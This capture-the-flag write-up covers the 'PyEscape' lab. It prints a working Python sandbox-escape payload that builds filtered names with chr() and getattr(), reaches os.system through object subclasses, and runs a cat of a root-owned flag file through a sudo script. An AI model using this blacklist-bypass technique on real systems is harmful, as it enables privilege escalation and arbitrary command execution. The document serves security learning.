## PyEscape

## Description

Welcome to my PyEscape playgroup. Use the provided SSH credentials `player:player123` and have fun.

## Exploitation

Ssh into the box as a regular user and first thing to check is if anything is running as `sudo`, since that’s the usual way to start with a box with given credential. Running `sudo l` shows that we can run a script called `svcdiag.py` as root with no password needed.

<img width="1478" height="517" alt="image" src="https://github.com/user-attachments/assets/8fb64460-932d-4841-92a2-4f2a8d8ecf80" />

If we try to check the content of the script directly it returned with permission denied, it’s locked so only root can read it. But we can access the svcdiag directory and see if there is any other file apart from the running script, a file blacklist.txt should be notice and it content can be view, base on the file name should already give it away that this are some of the things are not allowed to be executed while running the script. So basically none of this python tricks will work if we try them out.

<img width="1057" height="653" alt="image" src="https://github.com/user-attachments/assets/8c476a7f-bdd2-4da3-ae18-75d1d06f77bb" />

Luckily for us `getattr` and `chr` are not part of the blacklisted content, so the way around it is building every one of those banned words at runtime with `chr` instead of typing them out, since the filter only looks at what you actually typed and not what it turns into once it runs. So instead of using `().__class__.__base__.__subclasses__()` to get the list of direct subclasses of object that are currently loaded in that Python process we will have to convert each character in hex using `chr` to build and then `getattr` to access the attribute.

Basically our payload will look like this:

```
getattr(getattr(getattr((), chr(95)*2+chr(99)+chr(108)+chr(97)+chr(115)+chr(115)+chr(95)*2), chr(95)*2+chr(98)+chr(97)+chr(115)+chr(101)+chr(95)*2), chr(95)*2+chr(115)+chr(117)+chr(98)+chr(99)+chr(108)+chr(97)+chr(115)+chr(115)+chr(101)+chr(115)+chr(95)*2)()
```

<img width="1474" height="700" alt="image" src="https://github.com/user-attachments/assets/46e3765e-7069-4ff7-a3d0-52e2086120eb" />

And there goes the payload fired and dumps every class currently loaded in the interpreter.

Well going for the `subprocess Popen` in the dump list is out of option because the script never imports `subprocess`, so that class was never loaded to begin with. Going through the list instead of looking for anything `os` related, the main focus should be the `os._wrap_close` class sitting at some index, we just have to count through each class and get the proper index number of `os wrap` class.

Once the index is gotten, we will grab the class, dig into its init method’s globals, and pull system straight out of it, which basically gives `os system` without ever including `os` or `subprocess` anywhere. Calling it on a cat command, again we should remember that flag is also in the blacklist word, so to complete our payload we will avoid using flag as text and use `chr` instead and convert the value of flag in hex wrap eacy byte in `chr`, doing so should print the content of the flag.

```
>>> getattr(getattr(getattr(getattr(getattr((),chr(95)*2+chr(99)+chr(108)+chr(97)+chr(115)+chr(115)+chr(95)*2),chr(95)*2+chr(98)+chr(97)+chr(115)+chr(101)+chr(95)*2),chr(95)*2+chr(115)+chr(117)+chr(98)+chr(99)+chr(108)+chr(97)+chr(115)+chr(115)+chr(101)+chr(115)+chr(95)*2)().pop(140),chr(95)*2+chr(105)+chr(110)+chr(105)+chr(116)+chr(95)*2),chr(95)*2+chr(103)+chr(108)+chr(111)+chr(98)+chr(97)+chr(108)+chr(115)+chr(95)*2).pop(chr(115)+chr(121)+chr(115)+chr(116)+chr(101)+chr(109))(("cat /root/" + chr(102)+chr(108)+chr(97)+chr(103) + ".txt"))
flag{ece40482e853ed6f5942bd3b216c7d46}
0
>>>
```

<img width="1470" height="280" alt="image" src="https://github.com/user-attachments/assets/8b42c375-aa96-44ed-a657-c5bcc916d3ae" />

And there we have our flag.


